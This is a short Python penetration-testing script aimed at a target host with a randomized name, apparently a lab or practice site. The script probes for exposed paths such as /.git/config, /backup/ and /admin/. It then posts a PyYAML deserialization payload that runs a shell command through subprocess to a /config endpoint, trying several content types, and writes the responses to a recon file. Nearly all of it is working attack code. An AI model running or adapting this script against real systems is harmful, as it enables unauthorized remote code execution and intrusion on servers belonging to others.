import json, urllib.request, traceback

BASE='https://e144b6e1-6cb8-43e4-a1eb-527ca522abe4.redx.site'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
out=[]
def log(k,v=''):
    out.append(k+'='+ (v if isinstance(v,str) else json.dumps(v)))
def raw(method, path, data=None, ctype=None):
    h={'User-Agent':UA}
    if data is not None and isinstance(data,str): data=data.encode()
    if data is not None and ctype: h['Content-Type']=ctype
    r=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, dict(resp.headers), resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode('utf-8','replace')[:1500]
    except Exception as e:
        return -1, {}, 'ERR '+repr(e)
try:
    for p in ['/config','/admin/','/backup/','/.git/HEAD','/.git/config','/api/internal/','/api/health','/health','/api/']:
        s,h,b=raw('GET',p)
        log('GET '+p, f"{s} ct={h.get('Content-Type','?')} body={b[:400]!r}")
    # POST /config variants
    yaml_rce = '!!python/object/apply:subprocess.check_output [["id"]]\n'
    s,h,b=raw('POST','/config', yaml_rce, 'application/x-yaml')
    log('POST /config yaml ct=x-yaml', f"{s} {b[:600]!r}")
    s,h,b=raw('POST','/config', yaml_rce, 'application/yaml')
    log('POST /config ct=application/yaml', f"{s} {b[:600]!r}")
    s,h,b=raw('POST','/config', json.dumps({'config': yaml_rce}), 'application/json')
    log('POST /config json config field', f"{s} {b[:600]!r}")
    s,h,b=raw('POST','/config', 'config='+urllib.parse.quote(yaml_rce), 'application/x-www-form-urlencoded')
    log('POST /config form config field', f"{s} {b[:600]!r}")
    s,h,b=raw('POST','/config', yaml_rce, 'text/plain')
    log('POST /config text/plain', f"{s} {b[:600]!r}")
except Exception:
    out.append('FATAL '+traceback.format_exc())
open('pt-recon.txt','w').write('\n\n'.join(out))
